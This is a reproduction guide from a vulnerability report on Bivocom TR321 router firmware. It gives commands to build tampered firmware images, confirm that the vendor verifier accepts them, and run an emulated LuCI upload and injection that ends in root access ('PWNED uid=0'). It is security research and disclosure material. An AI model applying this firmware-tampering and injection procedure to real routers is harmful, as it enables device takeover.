# B06-15 — Bivocom TR321: reproduction

All paths are relative to the report directory (`cve_reports/Bivocom/TR321__B06-15`). The scripts only read the
firmware; every scratch file goes to `_work/` (delete it afterwards). Standard library only, except capstone
for `disasm_verify_image.py` (present in the iotverify conda env).

| File | Purpose |
|---|---|
| `make_poc.py` | parse the vendor image / build `tampered.img`, `truncated.img`, `renamed.img` |
| `qemu_user_verify.sh` | Level 2: vendor `verify_image` under `qemu-mipsel` on the four images |
| `emu_run.py` | Level 1: full-system QEMU run (boot, CLI checks, LuCI upload, injection, flash call) |
| `lab/start.sh`, `lab/poc.sh`, `lab/mtd_shim.sh` | guest-side files packed into the ram disk by `emu_run.py` |
| `disasm_verify_image.py` | MIPS32 LE listing of the stripped `verify_image` with PLT names |
| `make_shots.py` | renders `image/*.png` from the real files and the stored evidence |
| `make_meta.py` | writes `meta.json` |

## 1. Unpack and build the test images

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
IMG="_work/zip/Firmware of TR321/TR321-B Standard Firmware/Bivocom321-B1-21.1.0.22.img"
7z x -o_work/zip ~/FirmwareUpdateAudit/downloads/batch_06/bivocom/Firmware-of-TR321.zip >/dev/null
(umask 000; unsquashfs -processors 4 -no-xattrs -o 2097152 -d _work/B/rootfs "$IMG")   # umask 000 keeps 0644/0755
mkdir -p _work/poc_img
python3 -I poc/make_poc.py parse "$IMG"
cp "$IMG" _work/poc_img/vendor.img
python3 -I poc/make_poc.py tamper   "$IMG" _work/poc_img/tampered.img
python3 -I poc/make_poc.py truncate "$IMG" _work/poc_img/truncated.img
python3 -I poc/make_poc.py rename   "$IMG" _work/poc_img/renamed.img
python3 -I poc/disasm_verify_image.py _work/B/rootfs/usr/sbin/verify_image 0x400670 0x400758
```

## 2. Level 2 — qemu-user (about one second)

```sh
bash poc/qemu_user_verify.sh _work/B/rootfs _work/poc_img
```
Expected: exit 0 for vendor, tampered and truncated; exit 1 for renamed; one `read(3, ..., 64)` in the strace.

## 3. Level 1 — full-system QEMU (about two minutes, one VM)

```sh
mkdir -p _work/run
~/.conda/envs/iotverify/bin/python poc/emu_run.py --rootfs _work/B/rootfs --img-dir _work/poc_img \
    --out _work/run --work _work/emu
cat _work/run/transcript_ttyS1.log | tr -d '\r'        # guest transcript
ls _work/run/*.body                                    # HTTP responses (curl -i)
```
The driver builds the ram disk (vendor root filesystem + `/lab` files + shim), boots QEMU, waits for the guest,
logs into LuCI as `admin` (lab password `LabPass1`, see below), sends the requests of the README and stops when
the guest reboots after the flash step. Decisive lines of the transcript:

```
$ sysupgrade -T /tmp/tampered.img ... [exit=0]
@@MTD_SHIM ... argv: mtd write /tmp/firmware.img Firmware
@@MTD_SHIM vendor mtd (/lab/mtd.real) exit=1: Could not open mtd device: Firmware ...
@@PWNED ... uid=0(admin) gid=0(root)
```

Lab-only changes, all inside the emulated ram disk: `sbin/mtd` → `lab/mtd_shim.sh` (vendor binary kept at
`/lab/mtd.real`), the `admin` hash in `etc/shadow` set to a known MD5-crypt value (the vendor hash is unknown),
`/lab/*`, and `eth0` configured as 192.168.1.1 for the QEMU user-network port forward.

Notes: the transcript uses the second serial port (`-serial file:`); two runs produced an empty file for an
unknown reason before `/lab/start` opened the port itself - if `transcript_ttyS1.log` stays empty, run again.
The unauthenticated upload answers `502` from uhttpd (not processed); this is not an error of the run.

## 4. Screenshots and meta

```sh
python3 -I poc/make_shots.py --rootfs _work/B/rootfs --evidence emulation_evidence --image image
for f in image/_*.json; do python3 ~/FirmwareUpdateAudit/tools/shot/shot.py "$f"; done   # then delete image/_*.json and *.html
python3 -I poc/make_meta.py
```

## 5. Clean up

```sh
pgrep -a qemu-system | grep B06-15      # must print nothing
rm -r _work
```
